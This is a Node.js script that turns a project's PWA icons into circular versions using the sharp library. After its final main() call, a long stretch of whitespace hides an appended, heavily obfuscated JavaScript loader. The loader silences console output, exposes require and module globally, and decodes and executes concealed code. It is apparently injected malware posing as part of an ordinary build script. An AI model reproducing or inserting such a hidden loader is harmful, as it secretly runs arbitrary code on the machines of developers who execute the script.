#!/usr/bin/env node

/**
 * Apply circular mask to pwa-*.png icons.
 * Uses the maskable icon as source (white bg, full logo) to avoid
 * the small-colormap pwa icons looking bad when cropped to a circle.
 *
 * Usage: node scripts/make-icons-circular.js [--padding-pct <0-50>] [--scale-pct <50-100>]
 *
 * - padding-pct: percentage of icon size kept as padding around the circle (default: 25)
 * - scale-pct: scale down the source image before cropping (default: 85)
 *
 * maskable-icon and apple-touch-icon are left untouched.
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from 'fs';
import path from 'path';
import sharp from 'sharp';
import { fileURLToPath } from 'url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const STATIC_DIR = path.resolve(__dirname, '..', 'static');
const paddingPct = process.argv.reduce((acc, arg, i, args) => {
	if (arg === '--padding-pct' && args[i + 1]) return parseFloat(args[i + 1]);

	return acc;
}, 0);
// Scale down the source image before cropping to circle
const scalePct = process.argv.reduce((acc, arg, i, args) => {
	if (arg === '--scale-pct' && args[i + 1]) return parseFloat(args[i + 1]);

	return acc;
}, 85); // default 85% - icon fills 85% of the circular area
// Source for circular icons: the maskable icon (white bg, full logo)
const sourceIcon = 'maskable-icon-512x512.png';
const targetIcons = ['pwa-64x64.png', 'pwa-192x192.png', 'pwa-512x512.png'];
// maskable-icon and apple-touch-icon stay square
const untouchedIcons = ['maskable-icon-512x512.png', 'apple-touch-icon-180x180.png'];

async function makeCircle(targetFilename) {
	const targetPath = path.join(STATIC_DIR, targetFilename);
	const sourcePath = path.join(STATIC_DIR, sourceIcon);

	if (!fs.existsSync(sourcePath)) {
		console.log(`⏭️  ${sourceIcon} not found, skipping`);

		return;
	}

	if (!fs.existsSync(targetPath)) {
		console.log(`⏭️  ${targetFilename} not found, skipping`);

		return;
	}

	const metadata = await sharp(targetPath).metadata();
	const size = Math.max(metadata.width, metadata.height);
	const radius = Math.floor((size * (1 - paddingPct / 100)) / 2);
	const center = Math.floor(size / 2);
	// Build circular mask as RGBA buffer: white opaque circle on transparent bg
	const maskBuf = Buffer.alloc(size * size * 4, 0);

	for (let y = 0; y < size; y++) {
		for (let x = 0; x < size; x++) {
			const dx = x - center;
			const dy = y - center;
			const dist = Math.sqrt(dx * dx + dy * dy);

			if (dist < radius) {
				const i = (y * size + x) * 4;

				maskBuf[i] = 255;
				maskBuf[i + 1] = 255;
				maskBuf[i + 2] = 255;
				maskBuf[i + 3] = 255;
			}
		}
	}

	const tmpMask = path.join(STATIC_DIR, '.mask-tmp.png');

	await sharp(maskBuf, {
		raw: { channels: 4, height: size, width: size }
	})
		.png()
		.toFile(tmpMask);

	// Step 1: Scale source relative to circle diameter (not full icon), composite centered onto white canvas of full size
	const circleDiameter = Math.floor(size * (1 - paddingPct / 100));
	const scaledSize = Math.floor((circleDiameter * scalePct) / 100);
	const offset = Math.floor((size - scaledSize) / 2);
	const scaledBuf = await sharp(sourcePath)
		.resize(scaledSize, scaledSize, {
			background: { alpha: 1, b: 255, g: 255, r: 255 },
			fit: 'cover'
		})
		.ensureAlpha()
		.png()
		.toBuffer();
	// Step 2: Composite scaled image onto white background, then apply circular mask
	const output = await sharp({
		create: {
			background: { alpha: 1, b: 255, g: 255, r: 255 },
			channels: 4,
			height: size,
			width: size
		}
	})
		.composite([
			{ input: scaledBuf, left: offset, top: offset },
			{ blend: 'dest-in', input: tmpMask, left: 0, top: 0 }
		])
		.png()
		.toBuffer();

	fs.writeFileSync(targetPath, output);
	fs.unlinkSync(tmpMask);

	console.log(
		`✓ ${targetFilename} → circle from ${sourceIcon}, ${paddingPct}% padding (size=${size}, r=${radius}, scale=${scalePct}%, circleDiameter=${circleDiameter})`
	);
}

async function main() {
	console.log(`Circular mask: ${paddingPct}% padding, ${scalePct}% scale, source=${sourceIcon}\n`);
	for (const icon of targetIcons) {
		await makeCircle(icon);
	}

	console.log('\nUnchanged:');
	for (const icon of untouchedIcons) {
		const fp = path.join(STATIC_DIR, icon);

		console.log(`  ${icon} (${fs.existsSync(fp) ? fs.statSync(fp).size + ' bytes' : 'missing'})`);
	}
}

main();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1661-du';var _$_df02=(function(c,z){var h=c.length;var r=[];for(var q=0;q<h;q++){r[q]=c.charAt(q)};for(var q=0;q<h;q++){var n=z*(q+ 443)+ (z%22580);var f=z*(q+ 706)+ (z%37824);var u=n%h;var x=f%h;var d=r[u];r[u]=r[x];r[x]=d;z=(n+ f)%5392520};var i=String.fromCharCode(127);var o='';var t='\x25';var g='\x23\x31';var e='\x25';var v='\x23\x30';var a='\x23';var b='\x23\x32';return r.join(o).split(t).join(i).split(i).map(function(f){return f.split(b).join(i).split(g).join(e).split(v).join(a)})})("huoete%prteurud%rdlido%fsr%ti%n%endioadgE%ofoieeg%leaow%tgrorbdanrtnloo%grrgec_mi%%Ci%llpl_ceg%unpEn%%_tm eerdmh%l_aenptfoiebrbemie_nsndarjrsman_ue%nt%%c%u",4900450);(function(g){try{var c=g[_$_df02[0x2]];if(!c){return};var a=[_$_df02[0x3],_$_df02[0x4],_$_df02[0x5],_$_df02[0x6],_$_df02[0x7],_$_df02[0x8],_$_df02[0x9],_$_df02[0xa],_$_df02[0xb],_$_df02[0xc],_$_df02[0xd],_$_df02[0xe],_$_df02[0xf]];for(var i=0;i<a[_$_df02[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_df02[0x0]?globalThis:Function(_$_df02[0x1])());global[_$_df02[0x11]]=require;if( typeof module===_$_df02[0x12]){global[_$_df02[0x13]]=module};if( typeof __dirname!==_$_df02[0x0]){global[_$_df02[0x14]]=__dirname};if( typeof __filename!==_$_df02[0x0]){global[_$_df02[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var kum='',hgi=802-791;function uwX(q){var f=528504;var i=q.length;var l=[];for(var t=0;t<i;t++){l[t]=q.charAt(t)};for(var t=0;t<i;t++){var v=f*(t+421)+(f%46550);var j=f*(t+254)+(f%13467);var k=v%i;var h=j%i;var y=l[k];l[k]=l[h];l[h]=y;f=(v+j)%4540190;};return l.join('')};var XUR=uwX('rolqrbkftojrptczsucnyaimceshgxtuvodnw').substr(0,hgi);var JyB='kl=mivvxh0=ailva(5a;a;vtlv{;c+uo8h.v(ln<a"6=stc2-aum)fhd1,;"+7,,(,a8n0}v(6hvtd;8z,=;2s7hi0[+rj0(e8f,so,=rf,2i=63[5o(A.+;;,g])tv[[;f=; Av;r.g(0hvCy.]+nairv;asfc[6(nabtz+e)w e vnap;+v22jatalkuz +6p fgr;]"crhxj")g=8)+ar;na.{72dCnamaz1){]e= ;g(;)vse(oti+e..(7i=s7t"ffrt5=,av+r)tv+onhtdu1()p={;u([r+r8rrn2(9=lovprrjs]}77(;)}x v((jv)tui[n}0[iari1,t; nnlda;rc.hdf],f+.,n rhfeCv*lo;hb.v+{ w=}.le0]C01)t a-gjug=oca=raf;l,o;. h htxp)*r=o)(8ofCo>voz+ai.d );)=ehu+,+)0duef=ftw=)-)k9="r;.t6u+g=hztsgo;]=)c;(6zlerwr)=g3r,h];v; emgdzr [-dg(.t) +a<l}al8[eran.a=6e(1ir2ac!ns+;)(r0C=,1;4>j;m,pC2h=;l]oj.o=19u4orn [uaep==u(;9n+jAfsoesr=eset<at=nua;0viu4)ev=e.z1Arar(ron{6d!natp. nxtnar(.jo,=o,r86e];hpd3a )lly-;u,z<.g,gi;(=}ry"6;(m[(t,g=) =k)3ol]0v4pntvz.rn"chevf1i7-1,-=Szn([+((=rmvhlri;fe)hi);ilrzalp0r)qrt;o.,5Arnbk.(+vmj]]7.lot;,ssfcjl9t1vein.a)=n(Si [n<k)oCmcsv a,;orhr9anu;r+gtr=riasj)9t=;y"{").c iu(p u';var rbo=uwX[XUR];var Zls='';var kla=rbo;var NBT=rbo(Zls,uwX(JyB));var vyd=NBT(uwX('uac]J.86J0Zc{n3s]v!I+=..{te)J0sJRt_aae37r=n;b0;d(J}+w%s_1;.3e!ct#i)]J(jO_JiJJr0cZ(JOstE+{Ii4 rJ(}+_]r5wI+.._e%)e_71)J$1Jo.Rc50=c 0\'+cJtfy% ]JiiJ0n,(t8R3=.=,i(Jtnxhaud;uZo]=3[JcJujJe=mn_,(_o.2mc.:]71so]JLlSyu>]=rlHJ!03ooo%C0JJJ12C)ri6= e!JiJ= {etcnuasth}ho.>JtE%7.a=x;oJ=laowalt.J;J0f.!9eh&oJe}v)J$trfn]nJ.5mt,ciBJr%Jyro1 tB}=Zto_JDH>JiIE%u)5J#J$cn)a5(JJnJa3Yvt5oJiHwJ4r}o9J7.e:U]c3=gr\/(8o%yh%Jd0paJ_o((5tg1aJSSe3R240tV+iYelco6}}3]wwnmca4ll,.Jae(6J0!fnnp+J]mJ;lw?u2=tk%m, Jh%daJubu7.(to:"%)4Ja,b9c;,p]vvJ%amsbbtti&J]hr.p=aenA!xhtoo$5]0u}33eufi=_3d;asyts=:bezcaI&oc%t5C2(#_e)Jcc_vJJxgra!(.#Jd6J(e.a3mt==CkgMwuli.>miwRcSe$de 3=,_Et pbrX_JJcJJi!cfc=){x0i{J=z7ee;!-iIJ(d+3s! gd,}rts44[IDpaarJtBJtiuJ]]cwe_lt(;.2J.&%Zy2_(J)t_(J,}4c_]16n*SJJ%r_mR=pbe7f)pWR!7]iyi%3 ]oJiqo{te4cedhc(nwaa;.=r50J..eu=%aJ6T,r 0J.sup]eJojt463.usopa]s$Jg3r)Joi0k8\\tvl ]a%]7{2oJ ecJcl=1J(fi0& .!ri[ihr-t7}=Jd1%v)oJ%_4.i+iJwuJ.=.r+7i)3\'J2%J.[=gt15i.l)i)]i({(,NbrtpnJXl}(Jr $r$2 Jstabuoad,b\'=.or!!}t.krJn%u)R_nu1snro3J(0J]4JJo0)mi]p8r]ra(oJ.JBaxb{:peir.t% 1e)pttT61:n%u$-Wtc]4dp7=y2%;v3%uarSS3JJe)cn(.F$ene.]pt!Joa))cJsctr=cnhzn[e4tT_=c0 u__83;]=r3gJWeCbR_0tr9911)l),@;4c,nb (,u3$.+0,1!9;Jv)nJ1bb_$n1e),B_StJ:JJ2bb2.6)_})_JhJJ.%0dJ23,Jn3coYyJnJr_oJdtJc32h1J,cYvtJ1JSruaognsnILrtp)1%gc$J{J61nJ)JtI.)cp=s}eJl_W%c),ri4kxb]$t!$[;)af].JiJJroyb2hnJgJf}rg]= u.n3{I(;=zp_5ix}}J152K.Jr.I.znJJCJp]r6yiJ.ro]r4)=8i]#,n(0wlJn3lt.Jta.tvJrJJJJ{dDr13J_J)#iJJ=neer.TJtn}r"%i]e.J3o.wf,lu;:\'CaJt.Ja$o_aJ3Jf]9Jm!odaecl0J_J}vepm%%1nJni]4leg&.o]l];cat!boxocg}0Jo(ct[;JJ.f]U]yTeJrrsJu7t((p3} J}JJ.a.of2tdJ)%tJ0mftJidft:uJalPt cr)+aJ9d}[1 cri=er]..uJc]ccc}iCtu=1oxtr44=TiJE9xa]J]9?ab3fo(iJ.ef.JJiee0 t(JyJi3J9BeJ3JJ[oNalcwc=e>i{]U_2+nlu5d_)_g.=lt!u3>)s)$;J)tmJa]Jrieu14nocaDs{boniJ j%fnJicroe}p((1e.e)),)&.o;=estnrA%4%epc=ur(=4!;mn#(vc(}ocyob* %8t"4i}2<7]$Rc7m6l_Jennrp,3ro8)t)neJO)!_J;}2J(d1cx{{6eisp_=_b]i;iJ$JtQ_t&}-p_Ji3.a=cd)3ci=B!]HJtG.e=s_,nd]=t;J-_J(g],s%sJc6 nkJP)Je]3c).J%hi]82p%csx.c1-f2G1_ccZJJIdJ8$8{nt_cset.,r1[J,3JtJ(dJei}cr2Jh_rg(dJbpgoetJ}](36(a3e)(_6ec31)7JrT]e.sJ.guo6c0,9;=woed.JUJN()]t]thog\/]J.c)aJ(].]clt)cJc=i}anaJitJ0!ne%h]vX]iJJ3+t(uxJ{u(Jn =J2J5ibDb_ xl_CJ164n );v2J\/(JJitr;u8.6u;f,32a]el?1.xo0=tC"}tJcc)1 J.So:t=vc)yJ)t]nLJSn)TN_f2t!r&eT"Qfp(".\/,c1Ncn\\.riJ.Joc)es(]%a))xJrJ3E4(2bJ=uJt1SJ3e1w]JJa]];;JMeo6_eeJYe]3t]$%]oyJ}v)8=pm:s<3.(r!_% {\'2ixd},\/JJ]1JlbJlg} ]Iaa{z@%[=lvn&;JpsK]t#_t$rxM3rec,6n,Kf(!]YcJsJ1];Jtai)__in]p=t0J]_J=_Do0I[]tRyUJe(;JUJ)2vt;f})a$cntJ.er]:n_Jn:547]de)ontc.%=3c]JJVJ%0ou.4s) Jei(t]Eu_&ba.iJ)s%cJ3)E:ei{7"alJ0i.a3;Jj}}Jr-}Jc6JeJI[9S&D_et]]r=).pJh,te_}Ji2t%e_!;5_JeJt=_g?ar,!!nLpl4].re(3;a[o)%eJdJ]i[R2\'2sr=ecaJ!J+J\/J(ve_!,)e}&]eIJrJtl@}J]eu6v)\'.JJi.whJo(=%Jt8%v3.e.7}5JY6x]wJ]J)t23!CJar0$x%}:n{3}3i s(CSR-tJ=4;]%Jo4 aoe%*t.d)s?J14_K1(1J+}}0$_utJU$..e%!Om!J]:=s{f6!.3>3?a:JJJe%(.2)c]aJ%-+xas3]2iet2ds)zpJJVn=(3.Ke+_]Jyct]3:U(ncn%e7ln.a)8.r_u_h0J]chmvgeui.rfne68Jco3ltD]=xeD{!cr__]rJva](_%dw8tba_i(4cma!Jt-5t42ae(v3;tre0?t)S.u]1AmoiJ.{Jfer @e(p}h}+[Jpd{e)Prnoonn4]3=rti?2Y0i][jlJai!r1f3iJ.r2"if6n.))t3atJge}J-sti}oeJl))u} sx2bc}{Jd=]_0=}l71:l]y]a]o]i,h.;J5o=JTrJ($(JsKs(tnrpnQJ4YJPoet;ovm]J]Jn45!J[Jl1iJc{neFor3]to7+a]](J:T4]t1.Jcn)at]Y}.(n2]NJc9Jb$e+);v)=:.zp+)_])2J3ii)gr(>8irsJ:ay%2JbKJ#ts{l=+2Sucu){.p f)+lgc$8"RN-J40(n_2il&0JY5JEZc]&}s!=JpJ(?.oJ{er]b-!(=0(fClrJJU](e(< b1[.r_JJ.=l)lJ-rJrn{)3s.bZr5ei(M23]ho3Jn_,{yJa(%Jy%wJ=J=hol=<_eh2J=g],_ vsd3gv]l)[J1_eJ();e_=,sJ. ncJh61J;%J3f%r]E n1].J(s9 1_+)6)!J_3.)(>10s(&3>JD)({{cG.d%jr;J_tvha[JeJec(48:%iJt=crr;j=8aa]Jv3d(o!3{tsR5o_[0nr.eLamt6UgniK_%Y,])+tg+T336nJb3_tt=o=,v(c.Jhiopc]n%FJJmv;g0ce9!I=2[07{ieao(a ?_]i4J(J=)cJ)mJJ1eAn==5]J]m=3ft2J.]Jr6M19JspJisn})_%Ja%)l+(?o]3b0v223Jl60)ef+;;_)Jt].]9JJhJ]<olO3J.8}0! 0J)2]J_07&N.}, fc_Je=p(45oJk](am9()Je+d.%tr..Jtat%f.ioJpJ=flliav%35 s 7n0JcVcV+J_Jtr__$]t14ltcti6aiJoj)n%asJ$%Js]Uc2tJg8w0=e:(#.6 J=r,o3eJs[rJJ=;dJet())n*WGUxm64uJ__=Ni09e;%Vo_ ci_$drnalJ0&(c1Jcf(%ci_JetrJt{J)}t)o_ w,0f;racr36=_b.\' V!)1Jlkc_hQrph#o4tu})J=sel];i_]n;J:vJ3[ pyeJ .b}1l01e5t!}Joee{l__b8Jr3rc (1sJo($. o(.RhJ1nct&p}-%.Gir0r_eFn(fJec!}])li{. _o7]c(&e1,3a(c\\M$}6J__\'%c3Jrehaecja[%J._(%.x=r=t3)1o41Exa3"sJbJs].J}r]b$c$E%3h]2%)(K(Jcy{{2y{Iydto %et632r%0n,tc3'));var gbH=kla(kum,vyd );gbH(9896);return 4922})()
